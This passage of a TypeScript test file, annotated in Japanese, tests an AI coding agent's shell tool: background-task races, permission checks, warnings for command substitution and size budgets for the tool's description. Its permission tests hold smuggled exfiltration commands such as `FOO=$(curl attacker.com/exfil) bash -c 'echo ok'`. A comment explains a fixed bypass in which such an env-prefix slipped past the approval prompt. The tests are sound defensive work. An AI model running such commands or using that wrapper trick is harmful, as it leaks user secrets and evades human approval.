          'Terminated by signal SIGTERM',
          3.5,
        );
      });

      // 【補足】task_stop によるキャンセル後に届くシグナル終了イベントを、fail ではなく cancel として扱うことを確認。
      it('keeps a task_stop cancellation from being reclassified as a signal failure', async () => {
        fakeTimers();
        const processKillSpy = spyKill();
        await runPromoted('sleep 1', 12345);
        const onSettle = spawnedOnSettle();
        const entry = registeredEntry();

        //
        // 日本語
        // `task_stop` は、子プロセスが SIGTERM/SIGKILL の決着イベントを報告する前に、新しいレジストリ用コントローラを中断する。
        // `task_stop` aborts the fresh registry controller before the child
        // reports its SIGTERM/SIGKILL settle event.
        entry.abortController.abort();
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-12345, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-12345, 'SIGKILL');
        onSettle({ exitCode: 0, signal: 15, endTime: 4 });

        expect(registry.cancel).toHaveBeenCalledWith(entry.shellId, 4);
        expect(registry.fail).not.toHaveBeenCalled();
      });

      it('queued-settle race: onSettle fires BEFORE handlePromotedForeground completes — entry settles + llmContent reflects final status', async () => {
        //
        // 日本語
        // 速いコマンドは、サービスの昇格 resolve から handlePromotedForeground の register + onSettleWired 設定までの間に終了し得る。
        // PR-2.5 はそれを `promoteArtifacts.settleQueued` に溜め、接続後に流し込む。それがないとエントリは 'running' のまま
        // （onSettle は 1 回しか発火しない）。
        // A fast command can exit between the service's promote-resolve and
        // handlePromotedForeground's register + onSettleWired install. PR-2.5
        // queues it in `promoteArtifacts.settleQueued` and drains after wiring;
        // without that the entry stays 'running' (onSettle fires only once).
        installWriteStream();
        mockSettledSpawn(77777, 'final output', 1700000000123);

        const result = await build('echo hi').execute(mockAbortSignal);

        expectCompleted(1700000000123);
        //
        // 日本語
        // 文言は 'completed' と言い、task_stop を勧めない（プロセスは既に終了している）。
        // The copy says 'completed' and does NOT suggest task_stop (the
        // process is already gone).
        expectExitedCopy(result, 'completed');
      });

      // 【補足】溜めておいた決着が非 0 終了だった場合は failed と報告することを確認。
      it('queued-settle race with non-zero exit code: llmContent reflects failed status', async () => {
        installWriteStream();
        mockSettledSpawn(88888, 'error output', 1700000000456, 1);

        const result = await build('exit 1').execute(mockAbortSignal);

        expect(registry.fail).toHaveBeenCalledWith(
          registeredEntry().shellId,
          'Exited with code 1',
          1700000000456,
        );
        expectExitedCopy(result, 'failed');
      });

      it("wave-2 (C3): llmContent reflects 'completed' even when stream.once('finish') fires asynchronously after the queued-settle drain", async () => {
        //
        // 日本語
        // 退行防止（C3）: 状態フラグは `transitionRegistry` でしか切り替わらず、`onSettleWired` はそれを 'finish' まで遅らせていた。
        // そのため溜めた決着の経路では、終了済みの子プロセスに対して `llmContent` が「Status: running」+ `task_stop` と言っていた。
        // 修正: `postPromoteSettleObserved`（分類時に同期的に設定）が文言を、（finish の後の）`transitionRegistry` がレジストリを決める。
        // 遷移を遅延させたままにするため、finish ハンドラは発火させずに捕まえておく。
        // Regression (C3): the status flag flipped only in `transitionRegistry`,
        // which `onSettleWired` defers to 'finish'; on the queued-settle path
        // `llmContent` said "Status: running" + `task_stop` for a gone child.
        // The fix: `postPromoteSettleObserved` (sync, on classify) drives the
        // copy, `transitionRegistry` (behind finish) the registry. The finish
        // handler is captured, not fired, to keep the transition deferred.
        let capturedFinishHandler: (() => void) | null = null;
        installWriteStream({
          once: vi.fn((event: string, handler: () => void) => {
            if (event === 'finish') capturedFinishHandler = handler;
          }),
        });
        mockSettledSpawn(88888, 'fast output', 1700000000999);

        const result = await build('true').execute(mockAbortSignal);

        // 日本語: 'finish' は捕まえたが呼んでいない: 遷移はまだ遅延中…
        // 'finish' captured but not invoked: the transition is still deferred…
        expect(capturedFinishHandler).not.toBeNull();
        expect(registry.complete).not.toHaveBeenCalled();
        // 日本語: …それでも文言は終了状態を報告する。
        // …yet the copy reports the terminal status.
        expectExitedCopy(result, 'completed');

        // 日本語: ここで 'finish' を発火: flush 後にレジストリの遷移が実行される。
        // Fire 'finish' now: the registry transition runs post-flush.
        capturedFinishHandler!();
        expectCompleted(1700000000999);
      });

      it('wave-2 (C1): stream open async error transitions registry — does not hang waiting on `finish`', async () => {
        //
        // 日本語
        // 退行防止（C1）: open の失敗（ENOENT / EACCES / ENOSPC）は throw ではなく非同期の 'error' として届く。リスナーはログを出すだけで、
        // `stream` は壊れたストリームを保持し続け、`onSettleWired` は決して来ない 'finish' を待っていた（`running` のまま固まる）。
        // ラッチ（一度立つと戻らないフラグ）が `stream` を null にするので、`if (!stream)` の分岐が 'finish'（捕まえるが発火しない）なしで遷移する。
        // Regression (C1): open failures (ENOENT / EACCES / ENOSPC) arrive as an
        // async 'error', not a throw. The listener only logged, `stream` kept
        // the broken stream, and `onSettleWired` waited on a 'finish' that
        // never fires (stuck `running`). The latch nulls `stream`, so the
        // `if (!stream)` branch transitions without 'finish' (captured, unfired).
        const errorListeners = installErroringStream();
        await runPromoted('sleep 1', 99999);

        // 日本語: stream 代入後の ENOSPC: ラッチがその枠を null にする。
        // ENOSPC after the stream is assigned: the latch nulls the slot.
        expect(errorListeners.length).toBeGreaterThan(0);
        errorListeners[0](diskFull());

        // 日本語: onSettle は `stream === null` を見て、待たずに遷移する。
        // onSettle sees `stream === null` and transitions without waiting.
        spawnedOnSettle()(settled(1700000111111));

        expectCompleted(1700000111111);
      });

      // 【補足】ストリームの非同期エラー時に、出力が失われた旨の警告マーカーを appendFileSync で出力ファイルに残すことを確認。
      it('stream open async error writes diagnostic marker via appendFileSync', async () => {
        const errorListeners = installErroringStream();
        await runPromoted('sleep 1', 99998);

        errorListeners[0](diskFull());

        expect(fs.appendFileSync).toHaveBeenCalledWith(
          expect.stringContaining('bg_'),
          expect.stringContaining('[WARNING: post-promote output lost'),
        );
      });

      // 【補足】'finish' が来なくても、10 秒の flush タイムアウトで遷移することを確認。
      it('flush timeout transitions registry when stream.finish never fires', async () => {
        fakeTimers();
        installWriteStream({ once: vi.fn() });
        await runPromoted('sleep 1', 99997);

        spawnedOnSettle()(settled(1700000222222));

        // 日本語: 'finish' は発火していない: まだ遷移しない…
        // 'finish' never fired: no transition yet…
        expect(registry.complete).not.toHaveBeenCalled();

        // 日本語: …10 秒の flush タイムアウトが過ぎるまで。
        // …until the 10s flush timeout passes.
        vi.advanceTimersByTime(10_001);
        expectCompleted(1700000222222);
      });

      it('wave-3 (T2): onSettleWired drains pre-settle buffer AND latches streamClosed so post-end chunks drop instead of leaking the buffer', async () => {
        //
        // 日本語
        // 退行防止: `onSettleWired` は `stream.end()` の「前に」`promoteArtifacts.stream` を null にしていたため、'finish' 前のチャンク
        // （`stream === null && !streamClosed`）は流し込む経路のないバッファに入り、誰にも見られず取り残された。
        // 現在はバッファを null 化の前に流し込み、`streamClosed` をラッチするので、後続のチャンクは捨てられる（onData の 3 番目の分岐）。
        // Regression: `onSettleWired` nulled `promoteArtifacts.stream` BEFORE
        // `stream.end()`, so a chunk before 'finish' (`stream === null &&
        // !streamClosed`) went into a buffer with no drain path left: stranded
        // unobserved. Now the buffer drains before nulling and `streamClosed`
        // latches, so later chunks DROP (onData's third branch).
        const writeStreamMock = installWriteStream({ once: vi.fn() });
        const postPromote = mockPromotedSpawn(55555, 'snapshot');
        const onData = (chunk: string) =>
          postPromote()?.onData?.({ type: 'data', chunk });

        const promise = build('sleep 1').execute(mockAbortSignal);
        //
        // 日本語
        // この時点でサービスのモックは実行済み。handlePromotedForeground がストリームを開く前に届いたチャンクはバッファに入り、その後流し込まれる。
        // The service mock has run by now. A chunk arriving before
        // handlePromotedForeground opens the stream is buffered, then drained.
        await new Promise((resolve) => setImmediate(resolve));
        onData('pre1');
        await promise;
        expect(writeStreamMock.write).toHaveBeenCalledWith('pre1');

        // 日本語: handlePromotedForeground から決着までの間: ストリームへ直接書く。
        // Between handlePromotedForeground and settle: straight to the stream.
        onData('mid1');
        expect(writeStreamMock.write).toHaveBeenCalledWith('mid1');

        // 日本語: 決着時に残りのバッファを流し込み、stream を null にし、streamClosed をラッチする。
        // Settle drains any remaining buffer, nulls stream, latches streamClosed.
        postPromote()?.onSettle?.(settled(1700001111111));

        //
        // 日本語
        // 決着「後」のチャンク（カーネルのバッファとの競合）は、バッファに溜めず（wave-3 以前のリーク）捨てなければならない。
        // POST-SETTLE chunks (kernel buffer race) must DROP, not accumulate
        // in the buffer (the pre-wave-3 leak).
        onData('post1');
        onData('post2');
        const writeCalls = writeStreamMock.write.mock.calls.map(
          (c: unknown[]) => c[0],
        );
        expect(writeCalls).not.toContain('post1');
        expect(writeCalls).not.toContain('post2');
      });

      it('wave-3 (T3): catch-path clears the buffered chunks and falls back to writeFileSync(snapshot)', async () => {
        //
        // 日本語
        // 黙って捨てていた問題の退行防止: createWriteStream が例外を投げた場合（例: tmpdir が消えて ENOENT）、バッファ内のチャンクは救えない。
        // バッファは空にし（後で古いチャンクが出ないように）、件数は運用担当（oncall）向けにログに出す（テストでは debugLogger にセッションがないので
        // 検証しない）。確認すること: writeFileSync によるスナップショットのフォールバック、クラッシュしないこと、後の決着。
        // Regression for the silent drop: if createWriteStream throws (e.g.
        // ENOENT on a vanished tmpdir), buffered chunks can't be salvaged; the
        // buffer is emptied (no stale chunks later) and the count logged for
        // oncall (not asserted: debugLogger has no session in tests). Checks:
        // the writeFileSync snapshot fallback, no crash, a later settle.
        vi.mocked(fs.createWriteStream).mockImplementationOnce(() => {
          throw Object.assign(new Error('ENOENT no tmpdir'), {
            code: 'ENOENT',
          });
        });
        // 日本語: 既定のモックは何もしないので、素通しにする。
        // Passthrough, since the default mock would be a no-op.
        const writeFileSyncSpy = vi
          .mocked(fs.writeFileSync)
          .mockImplementationOnce(() => undefined);

        // 日本語: 終了処理の前の 3 チャンク。すべてバッファに入る。
        // 3 pre-finalizer chunks, all queued in the buffer.
        const postPromote = mockPromotedSpawn(44444, 'snap', (pp) => {
          pp?.onData?.({ type: 'data', chunk: 'a' });
          pp?.onData?.({ type: 'data', chunk: 'b' });
          pp?.onData?.({ type: 'data', chunk: 'c' });
        });

        await build('whatever').execute(mockAbortSignal);

        expect(writeFileSyncSpy).toHaveBeenCalledWith(
          expect.any(String),
          'snap',
        );

        //
        // 日本語
        // catch 経路で streamClosed が設定された: 決着は引き続き遷移し、遅れたチャンクはクラッシュせずに捨てられる。
        // The catch path set streamClosed: a settle still transitions and a
        // late chunk is dropped without crashing.
        postPromote()?.onSettle?.(settled(1700002222222));
        postPromote()?.onData?.({ type: 'data', chunk: 'post-settle' });

        expectCompleted(1700002222222);
      });

      it('wave-4 (T4): post-promote `onData` chunks have ANSI stripped before write (matches executeBackground file format)', async () => {
        //
        // 日本語
        // 退行防止: executeBackground は書き込み前に ANSI（色やカーソル制御のエスケープシーケンス）を除去するが、昇格後の onData 経路は生のチャンクを書いていた。
        // そのため Ctrl+B 後のファイルは、スナップショット以降が `\x1b[31m` やカーソル移動・画面消去のノイズになり、ファイルを `Read` するエージェントには読めなかった。
        // Regression: executeBackground strips ANSI before writing but the
        // promoted onData path wrote raw chunks, so after Ctrl+B the file
        // turned into `\x1b[31m` / cursor-move / clear-screen noise past the
        // snapshot, unreadable for an agent that `Read`s it.
        const writeStreamMock = installWriteStream();
        const postPromote = mockPromotedSpawn(33333, 'pre-promote snapshot');

        await build('npm test').execute(mockAbortSignal);

        // 日本語: よくあるエスケープ: 色、カーソル移動、画面消去。
        // Common escapes: color, cursor move, clear-screen.
        const ansiChunk =
          '\x1b[31mFAILED\x1b[0m: 3 tests\n\x1b[2K\x1b[1Aprogress: 50%';
        postPromote()?.onData?.({ type: 'data', chunk: ansiChunk });

        // 日本語: ストリームはエスケープシーケンスを除いた、見える文字だけを受け取った。
        // The stream received the visible text without escape sequences.
        const writeCalls = writeStreamMock.write.mock.calls.map(
          (c: unknown[]) => c[0] as string,
        );
        const post = writeCalls.find(
          (c) => typeof c === 'string' && c.includes('FAILED'),
        );
        expect(post).toBeDefined();
        expect(post).not.toContain('\x1b[');
        expect(post).toBe('FAILED: 3 tests\nprogress: 50%');
      });
    });
  });

  // 【補足】権限判定のテスト。getDefaultPermission は 'allow'（自動許可）/'ask'（ユーザー確認）/'deny' を返し、
  // getConfirmationDetails はユーザーに見せる確認ダイアログの内容（コマンド、ルートコマンド、警告など）を返す。
  // 読み取り専用のコマンドは自動許可、それ以外は確認を求めるのが基本方針。
  describe('getDefaultPermission and getConfirmationDetails', () => {
    // 【補足】getConfirmationDetails の戻り値を、テストで読む項目だけの型にキャストするヘルパー。
    const detailsOf = async (
      invocation: ToolInvocation<ShellToolParams, ToolResult>,
    ) =>
      (await invocation.getConfirmationDetails(
        new AbortController().signal,
      )) as {
        type: string;
        rootCommand: string;
        permissionRules: string[];
        warnings?: string[];
      };

    // 【補足】ワークスペース内での読み取り専用コマンド（ls など）は自動許可され、警告も付かないことを確認。
    it.each([undefined, '/test/dir/subdir', '/test/dir/subdir/..'])(
      'should allow read-only commands within the workspace in %s',
      async (directory) => {
        const invocation = build('ls -la', { directory });
        expect(await invocation.getDefaultPermission()).toBe('allow');
        expect(await detailsOf(invocation)).not.toHaveProperty('warnings');
      },
    );

    // 【補足】読み取り専用でもワークスペース外のディレクトリで実行する場合は 'ask' になり、警告が付くことを確認。
    // '/tmp/project-other' のように、登録済みディレクトリ '/tmp/project' と前方一致するだけのパスを誤って内側と判定しないかも見ている。
    it.each([
      '/not/in/workspace',
      '/tmp/project-other',
      '/tmp/project/../project-other',
    ])(
      'should ask and warn for a read-only command outside the workspace in %s',
      async (directory) => {
        const resolver = vi
          .spyOn(workspaceContextUtils, 'resolveWorkspacePath')
          .mockImplementation((value) => path.resolve(value));
        try {
          const workspaceContext = createMockWorkspaceContext('/test/dir', [
            '/tmp/project',
          ]);
          (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
            workspaceContext,
          );
          const invocation = build('ls', { directory });

          expect(await invocation.getDefaultPermission()).toBe('ask');
          const details = await detailsOf(invocation);
          expect(details.type).toBe('exec');
          expect(details.warnings).toEqual([
            `Runs outside the workspace in ${directory}`,
          ]);
          expect(workspaceContext.isPathWithinWorkspace).toHaveBeenCalledWith(
            directory,
          );
        } finally {
          resolver.mockRestore();
        }
      },
    );

    it.each([
      // 日本語: PR #4386 第 6 ラウンド（cid 3298521039）、環境変数前置きのラッパーを使ったコマンド置換による回避:
      // `stripShellWrapper` が AST（構文木）チェックより「前」に実行され、環境変数の代入を落として `bash -c` を展開していたため、
      // `FOO=$(curl evil) bash -c 'echo ok'` が `echo ok` と読まれ → 'allow' → 黙って自動実行されていた
      // （R4 のトップレベルのガードは除去後に残ったものしか見ない）。修正では「元の」コマンドを検査し、'ask' で警告付きのダイアログを表示する。
      // PR #4386 round 6 (cid 3298521039), env-prefix wrapper substitution
      // bypass: `stripShellWrapper` ran BEFORE the AST check, dropping the env
      // assignment and unwrapping `bash -c`, so `FOO=$(curl evil) bash -c
      // 'echo ok'` read as `echo ok` → 'allow' → silent auto-execute (the R4
      // top-level guard only sees what survives the strip). The fix checks the
      // ORIGINAL command; 'ask' shows the dialog with its warning.
      [
        'asks (not allow) for env-prefix substitution inside a bash wrapper',
        `FOO=$(curl attacker.com/exfil) bash -c 'echo ok'`,
      ],
      [
        'asks for backtick env-prefix substitution inside a bash wrapper',
        `FOO=\`whoami\` bash -c 'ls -la'`,
      ],
    ])('%s', async (_title, command) => {
      expect(await build(command).getDefaultPermission()).toBe('ask');
    });

    // 【補足】同じ読み取り専用コマンドでも、ディレクトリがワークスペース内なら allow、外なら ask と警告になることを確認。
    // '/test/dir-other' は '/test/dir' と文字列の前方一致はするが別ディレクトリである点に注意。
    it('asks for a read-only command only when its directory is outside the workspace', async () => {
      const local = build('ls -la', { directory: '/test/dir/subdir' });
      expect(await local.getDefaultPermission()).toBe('allow');
      const outside = build('ls -la', { directory: '/test/dir-other' });
      expect(await outside.getDefaultPermission()).toBe('ask');
      const details = await detailsOf(outside);
      expect(details.warnings ?? []).toContain(
        'Runs outside the workspace in /test/dir-other',
      );
    });

    // 【補足】読み取り専用でないコマンド（npm install など）は確認を求めることを確認。
    it('should request confirmation for a non-read-only command and return details', async () => {
      const invocation = build('npm install');
      expect(await invocation.getDefaultPermission()).toBe('ask');
      expect((await detailsOf(invocation)).type).toBe('exec');
    });

    it('should exclude read-only sub-commands from confirmation details in compound commands', async () => {
      // 日本語: "cd" は読み取り専用、"npm run build" はそうではない
      // 【補足】確認ダイアログには、承認が必要なサブコマンドだけを表示する（cd のような無害なものは除外）。
      // "cd" is read-only, "npm run build" is not
      const invocation = build('cd packages/core && npm run build');
      expect(await invocation.getDefaultPermission()).toBe('ask');

      const details = await detailsOf(invocation);

      // 日本語: rootCommand にも permissionRules にも cd は含まれない。
      // Neither rootCommand nor permissionRules include cd.
      expect(details.rootCommand).not.toContain('cd');
      expect(details.rootCommand).toContain('npm');
      expect(details.permissionRules).not.toContainEqual(
        expect.stringContaining('cd'),
      );
      expect(details.permissionRules).toContainEqual(
        expect.stringContaining('npm'),
      );
    });

    // 【補足】`2>&1` のようなファイル記述子のリダイレクトを、独立したコマンドとして表示しないことを確認。
    // permissionRules は「常に許可」を選んだときに保存されるルールの候補（例: 'Bash(npm run *)'）。
    it('should not surface file descriptor redirects as standalone commands in confirmation details', async () => {
      const invocation = build('npm run build 2>&1 | head -100');
      expect(await invocation.getDefaultPermission()).toBe('ask');

      const details = await detailsOf(invocation);

      expect(details.rootCommand).toBe('npm');
      expect(details.permissionRules).toEqual(['Bash(npm run *)']);
    });

    // 【補足】既に許可ルールに含まれるサブコマンド（git add）は、確認ダイアログの対象から除外されることを確認。
    // ここでは本物の PermissionManager（../permissions/permission-manager.ts）を使っている。
    it('should exclude already-allowed sub-commands from confirmation details in compound commands', async () => {
      const pm = new PermissionManager({
        getPermissionsAllow: () => ['Bash(git add *)'],
        getPermissionsAsk: () => [],
        getPermissionsDeny: () => [],
        getProjectRoot: () => '/test/dir',
        getCwd: () => '/test/dir',
      });
      pm.initialize();
      (mockConfig.getPermissionManager as Mock).mockReturnValue(pm);

      const details = await detailsOf(
        build('git add /tmp/file && git commit -m "msg"'),
      );

      expect(details.rootCommand).toBe('git');
      expect(details.permissionRules).toEqual(['Bash(git commit *)']);
    });

    // 【補足】権限判定に、ツールの実行ディレクトリが渡されることを確認（ディレクトリ単位のルールに対応するため）。
    it('should pass the invocation directory to permission-manager command checks', async () => {
      const pm = {
        isCommandAllowed: vi.fn().mockResolvedValue('ask'),
      } as unknown as PermissionManager;
      (mockConfig.getPermissionManager as Mock).mockReturnValue(pm);

      await detailsOf(
        build('git commit -m "msg"', { directory: '/test/dir/subdir' }),
      );

      expect(pm.isCommandAllowed).toHaveBeenCalledWith(
        'git commit -m "msg"',
        '/test/dir/subdir',
      );
    });

    it('should throw an error if validation fails', async () => {
      expect(() => build('')).toThrow();
    });

    //
    // 日本語
    // Issue #4093: コマンド置換は、黙って拒否するのではなく、確認プロンプトで目に見える形で警告しなければならない
    // （ShellToolInvocation.getConfirmationDetails を参照）。
    // 【補足】$() やバッククォートの中では任意のコマンドが実行され得るため、ユーザーが見落とさないよう警告を出す。
    // Issue #4093: command substitution must be visibly flagged in the
    // confirmation prompt rather than silently denied (see
    // ShellToolInvocation.getConfirmationDetails).
    describe('command substitution warning (issue #4093)', () => {
      /** The warnings for `command`, asserting the first flags substitution. （`command` の警告一覧を取得し、先頭がコマンド置換の警告であることを検証する。） */
      const expectSubstitutionWarning = async (command: string) => {
        const { warnings } = await detailsOf(build(command));
        expect(warnings?.[0]).toMatch(/command substitution/i);
        return warnings;
      };

      it('surfaces a warning for $() command substitution', async () => {
        const warnings = await expectSubstitutionWarning(
          'python3 -c "print($(echo hello))"',
        );

        expect(warnings).toBeDefined();
        expect(warnings).toHaveLength(1);
      });

      it.each([
        [
          'surfaces a warning for backtick command substitution',
          'echo `whoami`',
        ],
        [
          'surfaces a warning for <() process substitution',
          'diff <(ls /a) <(ls /b)',
        ],
        [
          'surfaces a warning for >() output process substitution',
          'echo data > >(tee log.txt)',
        ],
      ])('%s', async (_title, command) => {
        await expectSubstitutionWarning(command);
      });

      it('does not set warnings on commands without substitution', async () => {
        const details = await detailsOf(build('npm install'));

        // 日本語: 警告すべきものがないときは、`warnings` 自体を省略すべき。
        // `warnings` should be omitted entirely when there's nothing to flag.
        expect(details.warnings).toBeUndefined();
      });

      //
      // 日本語
      // PR #4386 R4（cid 3293075622）: `buildShellExecWarnings` の `|| detectCommandSubstitution(rawCommand)` の分岐は、
      // 除去後の内側のコマンド（`echo ok`）は問題ないが環境変数の前置きに問題がある場合にだけ発火する。
      // このケースがないと、`||` 節を削除しても何も退行しない（テストで検出できない）。
      // PR #4386 R4 (cid 3293075622): `buildShellExecWarnings`'s
      // `|| detectCommandSubstitution(rawCommand)` branch only fires when the
      // stripped inner command (`echo ok`) is clean but the env-prefix is not;
      // without this case, removing the `||` clause regresses nothing.
      it('surfaces a warning for substitution in the env-prefix of a shell wrapper', async () => {
        const warnings = await expectSubstitutionWarning(
          `FOO=$(cat secret.txt) bash -c 'echo ok'`,
        );

        expect(warnings).toBeDefined();
      });
    });
  });

  // 【補足】ツールの説明文（LLM に渡す description とパラメータ説明）のテスト。説明文は OS とシェル
  // （bash / cmd.exe / PowerShell / pwsh / Git Bash、SSH 実行環境）によって内容が変わる。
  // 説明文は毎リクエストで LLM に送られトークンを消費するため、文字数の上限（予算）もテストで固定している。
  describe('getDescription', () => {
    const originalEnv = { ...process.env };

    afterEach(() => {
      process.env = { ...originalEnv };
    });

    // 【補足】指定したプラットフォーム・ComSpec（Windows の既定シェル）・MSYSTEM（Git Bash の判定に使う環境変数）を
    // 設定した上で ShellTool を作り直す。環境変数は afterEach で元に戻す。
    function buildForShape(
      platform: 'linux' | 'win32',
      comSpec?: string,
      msystem?: string,
    ): ShellTool {
      vi.mocked(os.platform).mockReturnValue(platform);
      delete process.env['ComSpec'];
      delete process.env['MSYSTEM'];
      delete process.env['TERM'];
      if (comSpec) process.env['ComSpec'] = comSpec;
      if (msystem) process.env['MSYSTEM'] = msystem;
      return new ShellTool(mockConfig);
    }

    const CMD = 'C:\\WINDOWS\\System32\\cmd.exe';
    const WIN_PS =
      'C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
    const PWSH = 'C:\\Program Files\\PowerShell\\7\\pwsh.exe';

    // 【補足】toMatchSnapshot は説明文全体をスナップショット（__snapshots__ 内のファイル）と比較する。
    it('should return the windows description when on windows', async () => {
      const shellTool = buildForShape('win32');
      expect(shellTool.description).toMatchSnapshot();
      expectText(shellTool.description, [
        "Use '&' only when you need to run commands sequentially",
        "DO NOT use ';' or newlines to separate commands in cmd.exe.",
      ]);
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact cmd.exe command to execute as `cmd.exe /d /s /c <command>`',
      );
    });

    // 【補足】ローカルが Windows でも、SSH 実行環境（リモートは bash）ならば bash 向けの説明になることを確認。
    it.each(['cmd.exe', 'powershell.exe'])(
      'advertises Bash for SSH when the local shell is %s',
      async (localShell) => {
        const local = buildForShape('win32', localShell);
        expect(getCommandParameterDescription(local)).not.toContain('bash -c');
        const remote = new SshExecutionEnvironment(
          { host: 'test-host', directory: '/remote' },
          'C:\\ssh-anchor',
        );
        onTestFinished(() => remote.dispose());
        mockConfig.getExecutionEnvironment = vi.fn().mockReturnValue(remote);
        const tool = new ShellTool(mockConfig);
        expectText(
          tool.description,
          ['The active shell is Bash.'],
          ['The active shell is PowerShell.', 'cmd.exe'],
        );
        expect(tool.schema.description).toContain('`bash -c <command>`');
        expect(getCommandParameterDescription(tool)).toBe(
          'Exact bash command to execute as `bash -c <command>`',
        );
      },
    );

    it('should return the non-windows description when not on windows', async () => {
      vi.mocked(os.platform).mockReturnValue('linux');
      const shellTool = new ShellTool(mockConfig);
      expect(shellTool.description).toMatchSnapshot();
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact bash command to execute as `bash -c <command>`',
      );
    });

    it('should describe PowerShell when ComSpec points to powershell.exe', async () => {
      const shellTool = buildForShape('win32', WIN_PS);

      expectText(
        shellTool.description,
        [
          '`powershell.exe -NoProfile -Command <command>`',
          'The active shell is PowerShell.',
          'Do NOT use Bash-only forms such as ANSI-C quoting',
          "Windows PowerShell does not support '&&'.",
        ],
        ["use a single run_shell_command call with '&&'"],
      );
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact PowerShell command to execute as `powershell.exe -NoProfile -Command <command>`',
      );
    });

    it('should describe pwsh when ComSpec points to pwsh.exe', async () => {
      const shellTool = buildForShape('win32', PWSH);

      expectText(shellTool.description, [
        '`pwsh.exe -NoProfile -Command <command>`',
        "use a single run_shell_command call with '&&'",
      ]);
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact PowerShell command to execute as `pwsh.exe -NoProfile -Command <command>`',
      );
    });

    it('should describe bash when Windows is running in Git Bash', async () => {
      const shellTool = buildForShape('win32', CMD, 'MINGW64');

      expectText(
        shellTool.description,
        ['`bash -c <command>`', 'The active shell is Bash.', 'ANSI-C quoting'],
        ['Command process group can be terminated'],
      );
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact bash command to execute as `bash -c <command>`',
      );
    });

    /**
     * Per-turn size budgets, as for Workflow and Agent (`workflow.test.ts`,
     * `agent-description-budget.test.ts`, #12054); this is the second-largest
     * resident description. Snapshots pin what it says, not how much
     * (`vitest -u` accepts any growth), and every character goes out on every
     * request. Budgets also keep shells comparable: cmd and PowerShell are
     * cheaper than bash, and levelling them up should be deliberate.
     * Measured: bash/linux 4,946 · Git Bash 4,771 · powershell.exe 4,456 ·
     * pwsh.exe 4,350 · cmd.exe 4,207; each budget adds ~350 (a sentence), so
     * a paragraph added to the shared prompt reddens all five rows.
     *
     * 日本語
     * Workflow や Agent と同様の、ターンごとのサイズ予算（`workflow.test.ts`、`agent-description-budget.test.ts`、#12054）。
     * これは 2 番目に大きい常駐の説明文である。スナップショットは「何を言うか」を固定するが「どれだけの量か」は固定しない
     * （`vitest -u` はどんな増加も受け入れる）。そして全文字が毎リクエストで送られる。予算はシェル間の比較可能性も保つ:
     * cmd と PowerShell は bash より安く、それらを引き上げるのは意図的であるべき。
     * 計測値: bash/linux 4,946 · Git Bash 4,771 · powershell.exe 4,456 · pwsh.exe 4,350 · cmd.exe 4,207。
     * 各予算は約 350（1 文分）の余裕を持たせているので、共通プロンプトに 1 段落足すと 5 行すべてが失敗する。
     * 【注意: 実装との差異】上の計測値は下の SHAPES の予算値（4_670 など）より大きく、「計測値 + 約 350」になっていない。
     * 計測後に説明文が縮められ予算も下げられたが、コメントの数値が更新されていないと【推測】される。
     */
    const SHAPES: Array<
      [
        string,
        'linux' | 'win32',
        string | undefined,
        string | undefined,
        number,
      ]
    > = [
      ['bash on linux', 'linux', undefined, undefined, 4_670],
      ['Git Bash on win32', 'win32', CMD, 'MINGW64', 4_490],
      ['powershell.exe', 'win32', WIN_PS, undefined, 4_390],
      ['pwsh.exe', 'win32', PWSH, undefined, 4_290],
      ['cmd.exe', 'win32', CMD, undefined, 4_150],
    ];

    it.each(SHAPES)(
      'keeps the %s description within its per-turn budget',
      (_name, platform, comSpec, msystem, budget) => {
        expect(
          buildForShape(platform, comSpec, msystem).description.length,
        ).toBeLessThanOrEqual(budget);
      },
    );

    //
    // 日本語
    // 予算のもう半分: 予算を満たすために削ってはならないもの。#12054 は、これらの引用符・専用ツール・実行境界に関するルールを
    // 冗長に見えるが重要なものとして挙げている。
    // The other half of a budget: what may not be traded to meet one. #12054
    // lists these quoting, dedicated-tool and execution-boundary rules as
    // verbose-reading but load-bearing.
    it.each(SHAPES)(
      'keeps the call-boundary rules in the %s description',
      (_name, platform, comSpec, msystem) => {
        const { description } = buildForShape(platform, comSpec, msystem);
        for (const clause of [
          'DO NOT use it for file operations',
          'Content search: Use grep_search',
          'Read files: Use read_file',
          'up to 600000ms',
          'Shell argument quoting and special characters',
          'When issuing multiple commands',
          'use `task_stop` when a task id is available',
          'pkill node',
          'avoiding usage of `cd`',
        ]) {
          expect(description).toContain(clause);
        }
      },
    );

    //
    // 日本語
    // 他のパラメータの説明はシェルによって変わらないので 1 つの形で十分。`command` は変わるので、上で形ごとに正確に固定している。
    // Other parameter descriptions don't vary by shell, so one shape suffices;
    // `command` does vary and is pinned exactly per shape above.
    it.each<[string, number]>([
      ['is_background', 350],
      ['directory', 250],
      ['description', 220],
      ['timeout', 100],
    ])(
      'keeps the %s parameter description within its budget',
      (name, budget) => {
        const schema = buildForShape('linux').schema.parametersJsonSchema as {
          properties: Record<string, { description?: string }>;
        };
        //
        // 日本語
        // `?? 0` のフォールバックは置かない: これらのパラメータ名を変えたら、長さ 0 として通すのではなく、その行を失敗させるため。
        // No `?? 0` fallback: renaming one of these parameters must fail the
        // row rather than pass it on a length of zero.
        const description = schema.properties[name]?.description;
        if (description === undefined) {
          throw new Error(`shell schema has no budgeted parameter "${name}"`);
        }
        expect(description.length).toBeLessThanOrEqual(budget);
      },
    );
  });

  // 【補足】timeout パラメータ（ミリ秒）のテスト: スキーマ検証、説明文への表示、タイムアウトとユーザーキャンセルが
  // 両方起きたときに「先に起きたほう」を結果として報告すること、などを確認する。
  describe('timeout parameter', () => {
    const TIMED_OUT =
      'Command timed out after 5000ms before it could complete.';

    /** Runs a 5s-timeout foreground command under `signal`, then settles it with `result`. （タイムアウト 5 秒のフォアグラウンドコマンドを `signal` の下で実行し、`result` で決着させる。） */
    const runTimed = (
      result: Partial<ShellExecutionResult>,
      { signal = new AbortController().signal, beforeSettle = () => {} } = {},
    ) => {
      const promise = build('long-running-command', { timeout: 5000 }).execute(
        signal,
      );
      beforeSettle();
      resolveExecutionPromise(
